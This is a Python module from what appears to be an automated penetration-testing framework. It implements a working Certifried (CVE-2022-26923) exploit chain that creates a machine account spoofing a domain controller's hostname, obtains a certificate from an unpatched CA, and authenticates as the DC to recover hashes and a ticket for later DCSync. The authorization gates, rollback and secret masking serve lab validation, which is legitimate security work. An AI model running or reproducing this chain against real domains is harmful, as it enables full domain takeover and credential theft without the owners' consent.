"""Certifried (CVE-2022-26923) validation executor -- FULL (N1), synchronous.

Certifried abuses a machine-account's control over its own ``dNSHostName`` on an
UNPATCHED CA (no SID security extension, pre-May-2022): create a computer
(MachineAccountQuota>0), set its ``dNSHostName`` to a DC's, request a
Machine-template cert, and PKINIT as the DC. Synchronous (no listener), like
ADCS-ESC1:

    certipy-ad account create -user <new> -pass *** -dns <dc_fqdn>   (MUTATING; MAQ>0)
    certipy-ad req -u <new>$ -template Machine -ca <ca> -target <ca_host>  (issue pfx)
    certipy-ad auth -pfx <issued>.pfx -dc-ip <dc>                    (PKINIT as the DC)
    terminal ok  <=> a cert was issued AND PKINIT succeeded
    ROLLBACK (H2, non-vacuous positive confirmation): delete the created computer,
        then re-read via LDAP requiring BOTH a positive read-success marker (the
        bind actually succeeded -- the read RAN) AND the created computer ABSENT
        (mirror rbcd.py's read-back: header present AND principal absent); plus
        destroy the issued pfx (ESC1 ``removed>=1`` rule). mutating -> VERIFIED
        rollback required.

H1 -- scoring identity: the facet keys CERTIFRIED on the CA host
(``{host_id, domain}``), the unpatched entity -- NOT the
impersonated DC. ``target_identity`` therefore emits the CA host (``ca_host``)
merged with the config domain (mirrors ADCS-ESC1). If this ever emitted the DC
host it would score ``not-proved`` (truth says the DC is not the Certifried-
vulnerable entity).

Capability-state metadata (toward C): ``pre={S0_USER_CREDS}``, ``eff={DC_TGT}``.
H3 -- composed rollback: standalone this deletes the created computer + destroys
the pfx immediately; as a composable FRONT by C it DEFERS to chain teardown (so
it does not destroy the ``.ccache``/``dc_tgt`` a downstream DCSync consumes). C
honours ``composable_rollback_defers``; N1 only declares it.

``verified_recipe=True`` after owned-lab low-privilege CLI and composed
CERTIFRIED→DCSYNC proofs with a separate stored cleanup identity and an
independent scorer. The created-account
password / issued pfx / recovered NT hash / operator password are SECRETS: local
vars / masked argv only, never in the receipt.
"""
from __future__ import annotations
from .. import netresolve

import re
import secrets
from dataclasses import replace
from pathlib import Path
from typing import Any, Optional

from ..recommend import (ParamSpec, ParamValue, values,
                         validate_sam_name, sam_name_warning)
from .. import proof
from .. import states
from ._reveal_common import key_material, pkinit_hashes
from ._rollback_common import key_material_obligation, key_material_paths
from .base import (SecretReveal, ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv, Capability, CAP_CCACHE)
from .coercion import machine_account, _short_name


# ---- certipy / nxc output markers pinned to owned-lab CLI output --------------
_RE_ACCOUNT_CREATED = re.compile(
    r"(Successfully created account|Successfully added (machine|computer) account|"
    r"account created)", re.I)
_RE_ACCOUNT_DELETED = re.compile(
    r"(Successfully deleted(?: account| (?:machine|computer) account|\s+['\"])|"
    r"account deleted)", re.I)
_RE_REQ_ISSUED = re.compile(
    r"(Saved certificate and private key|Successfully requested certificate|"
    r"Got certificate with UPN)", re.I)
_RE_PFX_PATH = re.compile(
    r"Sav(?:ed|ing) certificate and private key to ['\"]?([^'\"\s]+\.pfx)", re.I)
_RE_AUTH_PRINCIPAL = re.compile(
    r"(?im)^\s*\[[*+]\]\s+Got hash for\s+['\"]?(?P<principal>[^'\":\s]+)")
_RE_CCACHE = re.compile(
    r"Sav(?:ed|ing) credential cache to ['\"]?([^'\"\s]+\.ccache)", re.I)
# nxc ldap bound/authenticated successfully (the read-back actually RAN). A
# transport-failed read lacks this, so an "absent" result is never vacuous.
_RE_LDAP_BIND_OK = re.compile(r"\bLDAP\b.*\[\+\]", re.I)


def certifried_computer(base: str) -> str:
    """Recommended new computer for a Certifried validation: ``<user>_cmp_certifried``."""
    return f"{base}_cmp_certifried"


class CertifriedExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "CERTIFRIED"
    technique_class = "adcs"
    terminal_kind = "cert_issued_and_used"
    mutating = True
    verified_recipe = True
    # Capability-state metadata (toward C): a front from operator creds to a
    # DC-context TGT (PKINIT with the issued machine cert).
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.DC_TGT})
    # H3: per-edge rollback is standalone-only; composed, it defers to teardown.
    composable_rollback_defers = True
    recipe_ref = ("N1 CERTIFRIED (CVE-2022-26923) = certipy account create -dns "
                  "<dc_fqdn> (MAQ>0) ; certipy req -template Machine -ca <ca> "
                  "-target <ca_host> ; certipy auth -pfx (PKINIT as DC) ; ROLLBACK "
                  "delete computer + positive LDAP read-back + destroy pfx "
                  "(owned-lab CLI + composed chain proved)")

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        entity = finding.entity or {}
        ca_host_default = entity.get("ca_host") or finding.host or ""
        base = ctx.config.principal_base
        return [
            ParamSpec(
                name="ca_host", kind="target_host",
                description="The CA host (certipy -target) -- the unpatched entity "
                            "the proof is keyed on (H1). Use its hostname.",
                recommended=ca_host_default,
                rationale="The host of the aranum AD CS finding (#66142).",
            ),
            ParamSpec(
                name="ca", kind="free",
                description="The issuing Certificate Authority name (certipy -ca).",
                recommended=entity.get("ca"),
                rationale="The AD CS CA aranum promoted; override per engagement.",
            ),
            ParamSpec(
                name="new_computer", kind="computer_name",
                description="New computer account to create; its dNSHostName is set "
                            "to the DC's (the CVE-2022-26923 spoof).",
                recommended=certifried_computer(base),   # <user>_cmp_certifried
                rationale="Derived from the supplied principal (mirrors the owner "
                          "worked example, #66142).",
                validator=validate_sam_name, advisory=sam_name_warning,
            ),
            ParamSpec(
                name="dc_fqdn", kind="target_host",
                description="The DC whose dNSHostName the created computer spoofs "
                            "(and is impersonated as via PKINIT). Operator-supplied.",
                recommended="",
                rationale="No safe default; the operator names the DC FQDN to spoof.",
                required=False,
            ),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        # H1: CERTIFRIED keys on the CA host {host_id, domain} (the unpatched
        # entity), NOT the impersonated DC -- mirror ADCS-ESC1.
        ca_host = (params["ca_host"].value if "ca_host" in params else None) \
            or (finding.entity or {}).get("ca_host") or finding.host or ""
        return {**ctx.config.resolve_target_identity(ca_host),
                "domain": ctx.config.domain}

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        dc = ctx.config.dc_ip
        return [
            f"certipy-ad account create -user {v['new_computer']} -pass *** "
            f"-dns {v.get('dc_fqdn') or '<dc_fqdn>'} -dc-ip {dc}  (MUTATING; MAQ>0)",
            f"certipy-ad req -u {v['new_computer']}$ -template Machine -ca {v['ca']} "
            f"-target {v['ca_host']}  (issue pfx)",
            f"certipy-ad auth -pfx *** -dc-ip {dc}  (PKINIT as the DC)",
            "ROLLBACK (MUTATING): certipy account delete + positive LDAP read-back "
            "(bind-ok AND computer absent) + destroy issued pfx",
        ]

    # ---------------------------------------------------------------- auth argv
    def _op_auth_argv(self, cfg) -> list[str]:
        """certipy operator-auth flags: ``-u op@dom`` + the secret flag (masked)."""
        argv = ["-u", f"{cfg.username or ''}@{cfg.domain}"]
        if cfg.nt_hash:
            argv += ["-hashes", cfg.nt_hash]
        elif cfg.aes_key:
            argv += ["-aesKey", cfg.aes_key]
        elif cfg.password is not None:
            argv += ["-p", cfg.password]
        return argv

    def _nxc_auth(self, cfg) -> list[str]:
        """NetExec operator-auth flags for the LDAP read-back (secrets masked)."""
        return netresolve.nxc_auth_flags(cfg)

    # ---------------------------------------------------------------- execute
    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        # Private recovery channel, populated before downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        ca_host = v["ca_host"]
        ca = v["ca"]
        new = v["new_computer"]
        dc_fqdn = v.get("dc_fqdn") or ""
        new_pass = secrets.token_urlsafe(18)             # secret, never stored
        op_auth = self._op_auth_argv(cfg)
        dc = cfg.dc_ip
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        # 1) create the controlled computer (MUTATING, gated; needs MAQ>0) ----
        verdict = ctx.authorizer.authorize(
            "certifried_account_create", {"computer": f"{new}$", "dns": dc_fqdn})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "certifried_account_create"
            errors.append("gate_denied:certifried_account_create")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "certifried_account_create"

        create_argv = ["certipy-ad", "account", "create", *op_auth, "-dc-ip", dc,
                       "-user", new, "-pass", new_pass, "-dns", dc_fqdn]
        ctx._pending_teardown = key_material_obligation(
            out_dir, computer=new, dc_fqdn=dc_fqdn, certificate_possible=False)
        res = ctx.runner.run(create_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        create_ok = bool(_RE_ACCOUNT_CREATED.search((res.stdout or "") + (res.stderr or "")))
        record("account_create", create_argv, res, create_ok,
               note="computer created" if create_ok else "create failed")
        if not create_ok:
            errors.append("account_create_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        mutation["applied"] = True                       # a computer WAS created

        # 2) request a Machine-template cert on the (unpatched) CA ------------
        req_argv = ["certipy-ad", "req", "-u", f"{new}$@{cfg.domain}", "-p", new_pass,
                    "-dc-ip", dc, "-ca", ca, "-template", "Machine", "-target", ca_host]
        ctx._pending_teardown["certificate_possible"] = True
        res = ctx.runner.run(req_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        req_out = (res.stdout or "") + (res.stderr or "")
        issued_ok = bool(_RE_REQ_ISSUED.search(req_out))
        pfx = self._parse_pfx(req_out, out_dir, new)     # secret path
        ctx._pending_teardown["pfx"] = pfx
        impersonated = machine_account(dc_fqdn) or (f"{_short_name(dc_fqdn)}$" if dc_fqdn else "<dc>$")
        # The certificate's subject is the new computer until PKINIT proves a
        # different mapped identity. Do not label the raw PFX as a DC credential.
        artifact["_reveal"].extend(key_material(self.technique, "pfx", f"{new}$", pfx))
        record("cert_request", req_argv, res, issued_ok,
               note="cert issued" if issued_ok else "request failed")
        if not issued_ok:
            errors.append("cert_request_failed")
            self._rollback(ctx, cfg, new, dc_fqdn, mutation, steps, errors, pfx, None, record)
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # 3) PKINIT with the issued pfx -> authenticate AS the DC -------------
        auth_argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", dc]
        res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        auth_out = (res.stdout or "") + (res.stderr or "")
        observed = _RE_AUTH_PRINCIPAL.search(auth_out)
        observed_principal = observed["principal"] if observed else ""
        observed_account, _, observed_domain = observed_principal.partition("@")
        observed_account = observed_account.rsplit("\\", 1)[-1]
        auth_ok = bool(res.returncode == 0 and not res.error and not res.timed_out
                       and observed_account.casefold() == impersonated.casefold()
                       and (not observed_domain or observed_domain.casefold() == cfg.domain.casefold()))
        ccache = self._parse_ccache(auth_out, out_dir)
        ctx._pending_teardown["ccache"] = ccache
        if auth_ok:
            artifact["_reveal"].extend(key_material(self.technique, "ccache", impersonated, ccache))
            artifact["_reveal"].extend(pkinit_hashes(self.technique, impersonated, auth_out))
        record("cert_auth", auth_argv, res, auth_ok,
               note="pkinit ok" if auth_ok else "pkinit failed")
        if not auth_ok:
            errors.append("cert_auth_failed")

        cert_used_ok = bool(issued_ok and auth_ok)
        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=cert_used_ok, impersonated=impersonated,
            predicate=(f"created computer {new}$ with the dNSHostName of {dc_fqdn or '<dc>'} "
                       f"(MAQ>0), requested a Machine certificate on the unpatched CA {ca} "
                       f"({ca_host}), and used it for PKINIT as {impersonated} (CVE-2022-26923)"),
            proof_token=proof.proof_token("CERTIFRIED", cfg.domain, ca_host, ca, new,
                                          "certifried_pkinit"),
            extra={"ca_host": _short_name(ca_host), "ca": ca, "new_computer": f"{new}$"})

        # 4) rollback OR defer (H3/B3). We created a computer, so a mutation exists.
        if ctx.composed and self.mutating:
            # DEFER: keep the created computer + issued pfx/ccache alive so a
            # downstream DCSync can use this DC_TGT; the engine deletes the
            # computer + destroys the pfx at chain teardown and VERIFIES it (H4).
            steps.append(StepRecord(
                name="rollback_deferred", ok=True, argv_display=[], returncode=None,
                note="rollback DEFERRED to chain teardown (composed front)"))
            complete = bool(issued_ok and auth_ok)
            finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)
            ctx._pending_teardown.update(
                method="certipy account delete + LDAP read-back + destroy pfx",
                pfx=pfx, ccache=ccache)
            artifact["teardown_obligation"] = ctx._pending_teardown
            if auth_ok:
                artifact["_composed_products"] = {
                    "ccache": ccache, "pfx": pfx, "principal": impersonated}
            return artifact

        # Standalone: delete + verify + destroy pfx immediately.
        self._rollback(ctx, cfg, new, dc_fqdn, mutation, steps, errors, pfx, ccache, record)
        if mutation["applied"]:
            errors.append(f"advisory:rotate_credentials:{impersonated}@{cfg.domain}")
        complete = bool(issued_ok and auth_ok and mutation["rollback"]["verified"])
        return finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)

    # ---------------------------------------------------------------- composition (C)
    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        """Expose the PKINIT ccache (DC-context TGT) as a threadable ``DC_TGT`` (B2);
        a downstream DCSync authenticates as the spoofed DC via ``KRB5CCNAME``. The
        ccache PATH is a secret and stays in-memory only."""
        # Keep the universal named-secret contract (including exception-time
        # recovery). A raw PFX/ccache from an unproved mapping must not become
        # a usable identity after the newly created computer is torn down.
        credentials = super().produced(ctx, finding, params, artifact)
        proved_mapping = any(r.kind == "nt_hash" and r.technique == self.technique
                             for r in artifact.get("_reveal", []))
        if not proved_mapping:
            credentials = [c for c in credentials if c.secret_type not in {"pfx", "ccache"}]
        prod = artifact.get("_composed_products") or {}
        ccache = prod.get("ccache")
        cache_path = Path(ccache) if ccache else None
        if (cache_path is None or not cache_path.is_file() or cache_path.is_symlink()
                or not cache_path.resolve().is_relative_to(Path(ctx.output_dir).resolve())):
            return credentials
        return [Capability(state=states.DC_TGT, channel=CAP_CCACHE,
                           value=ccache, principal=prod.get("principal"))] + credentials

    def teardown(self, ctx, obligation) -> dict:
        """Deferred rollback (B3): delete the created computer, positively confirm
        its absence via LDAP read-back, and destroy the issued pfx -- the same
        verified rollback as standalone, run at chain teardown."""
        o = obligation or {}
        new = o.get("computer")
        if not new and not o.get("pfx"):
            return {"performed": False, "verified": True, "method": None,
                    "note": "nothing to tear down"}
        cfg = ctx.config
        mutation = {"applied": True,
                    "rollback": {"performed": False, "method": None, "verified": False}}
        steps: list[StepRecord] = []
        errors: list[str] = []

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        self._rollback(ctx, cfg, new, o.get("dc_fqdn") or "", mutation,
                       steps, errors, o.get("pfx"), o.get("ccache"), record,
                       key_paths=key_material_paths(o),
                       certificate_possible=o.get("certificate_possible", False))
        return {"performed": mutation["rollback"]["performed"],
                "verified": mutation["rollback"]["verified"],
                "method": mutation["rollback"]["method"],
                "note": ("; ".join(errors) if errors
                         else "computer deleted + pfx destroyed (read-back confirmed)")}

    # ---------------------------------------------------------------- rollback
    @staticmethod
    def _cleanup_config(cfg, errors):
        """Use an optional stored cleanup identity only for delete/read-back."""
        if not cfg.cleanup_username:
            return cfg
        if (not cfg.cleanup_domain or cfg.cleanup_domain.casefold() != cfg.domain.casefold()
                or not any((cfg.cleanup_password, cfg.cleanup_nt_hash, cfg.cleanup_aes_key))):
            errors.append("cleanup_credential_scope_invalid")
            return cfg
        return replace(cfg, username=cfg.cleanup_username,
                       password=cfg.cleanup_password, nt_hash=cfg.cleanup_nt_hash,
                       aes_key=cfg.cleanup_aes_key)

    def _rollback(self, ctx, cfg, new, dc_fqdn, mutation, steps, errors,
                  pfx, ccache, record, *, key_paths=(), certificate_possible=False) -> None:
        """Delete the created computer, verify via a POSITIVE LDAP read-back (the
        bind succeeded AND the computer is absent -- never a vacuous empty query),
        and destroy the issued pfx key material (H2)."""
        if not mutation["applied"]:
            return
        dc = cfg.dc_ip
        if ctx.authorizer.authorize("rollback", {"computer": f"{new}$"}) == "denied":
            errors.append("gate_denied:rollback")
            return
        mutation["rollback"]["performed"] = True
        mutation["rollback"]["method"] = (
            "certipy account delete ; LDAP read-back (bind-ok AND computer absent) ; "
            "destroy issued pfx")

        cleanup_cfg = self._cleanup_config(cfg, errors)
        cleanup_auth = self._op_auth_argv(cleanup_cfg)

        del_argv = ["certipy-ad", "account", "delete", *cleanup_auth, "-dc-ip", dc, "-user", new]
        # Certipy 5 asks for confirmation on stdin and otherwise exits after
        # EOF without deleting the object, sometimes with return code zero.
        res = ctx.runner.run(del_argv, timeout=cfg.tool_timeout_s, input_data="y\n")
        del_ok = bool(_RE_ACCOUNT_DELETED.search((res.stdout or "") + (res.stderr or "")))
        record("rollback_delete_computer", del_argv, res, del_ok)

        # Positive-confirmation read-back: query for the created computer OR a
        # control object (the DC's own account) so the read provably RAN; cleared
        # iff the bind succeeded AND the created computer no longer appears.
        dc_short = _short_name(dc_fqdn)
        read_filter = (f"(|(sAMAccountName={new}$)(sAMAccountName={dc_short}$))"
                       if dc_short else f"(sAMAccountName={new}$)")
        read_argv = ["nxc", "ldap", dc, *self._nxc_auth(cleanup_cfg), "--query", read_filter,
                     "sAMAccountName"]
        res = ctx.runner.run(read_argv, timeout=cfg.tool_timeout_s)
        read_out = res.stdout or ""
        cleared = (bool(_RE_LDAP_BIND_OK.search(read_out))
                   and f"{new}$".lower() not in read_out.lower())
        record("rollback_verify_read", read_argv, res, cleared,
               note="computer absent (read confirmed)" if cleared else "deletion not confirmed")

        # Destroy the issued pfx key material; required only when a cert was issued.
        if ctx._pending_teardown is not None:
            key_paths = [*key_paths, *key_material_paths(ctx._pending_teardown)]
            certificate_possible = (certificate_possible
                                    or ctx._pending_teardown.get("certificate_possible", False))
        paths = list(dict.fromkeys(p for p in [pfx, ccache, *key_paths] if p))
        had_key_material = any(Path(p).exists() for p in paths)
        destroyed = self._destroy_key_material(paths, steps)
        pfx_ok = destroyed or (not had_key_material and not certificate_possible)

        mutation["rollback"]["verified"] = bool(del_ok and cleared and pfx_ok)
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")

    @staticmethod
    def _destroy_key_material(paths, steps) -> bool:
        """Delete each key-material file; True iff >=1 real artifact destroyed AND
        none remain (the ESC1 non-vacuous rule)."""
        targets = [Path(p) for p in paths if p]
        removed = 0
        for fp in targets:
            try:
                if fp.exists():
                    fp.unlink()
                    removed += 1
            except OSError:
                pass
        gone = all(not fp.exists() for fp in targets)
        verified = gone and removed >= 1
        steps.append(StepRecord(
            name="destroy_key_material", ok=verified, argv_display=[], returncode=None,
            note=(f"{removed} artifact(s) destroyed" if verified
                  else "key material not confirmed destroyed")))
        return verified

    # ---------------------------------------------------------------- helpers
    @staticmethod
    def _parse_pfx(stdout: str, out_dir: Path, new: str) -> str:
        """The issued pfx path (SECRET: masked in argv, never stored). Prefer the
        path certipy reports; fall back to ``<new>.pfx`` in the run dir."""
        m = _RE_PFX_PATH.search(stdout)
        if m:
            raw = m.group(1).strip()
            p = Path(raw)
            return str(p if p.is_absolute() else out_dir / p)
        return str(out_dir / f"{(new or 'cert').lower()}.pfx")

    @staticmethod
    def _parse_ccache(stdout: str, out_dir: Path) -> Optional[str]:
        m = _RE_CCACHE.search(stdout)
        if not m:
            return None
        raw = m.group(1).strip()
        p = Path(raw)
        return str(p if p.is_absolute() else out_dir / p)

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
